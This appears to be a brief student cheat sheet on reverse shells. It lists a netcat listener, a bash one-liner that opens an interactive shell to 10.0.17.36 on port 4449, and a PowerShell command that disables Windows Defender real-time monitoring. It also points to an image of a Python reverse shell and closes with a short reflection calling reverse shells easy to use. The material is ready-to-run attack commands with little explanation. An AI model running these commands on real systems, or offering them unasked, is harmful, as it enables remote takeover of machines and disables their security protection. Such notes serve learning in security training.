## Reverse Shells
* `nc -nlvp (port #)`
* `/bin/bash -i >& /dev/tcp/10.0.17.36/4449 0>&1`
### Disable Windows Defender
* `Set-MpPreference -DisableRealtimeMonitoring $true`
### Python Reverse Shell
![image](https://github.com/user-attachments/assets/8cf7e1a2-527b-4fc2-b1fb-3e811b9ed912)

* Credits to SwisskyRepo

## Reflection
* Reverse Shells is definitely an interesting way of communicating with another computer. I personally don't think reverse shells are all that complex, I think they're fairly easy to use and take advantage of. 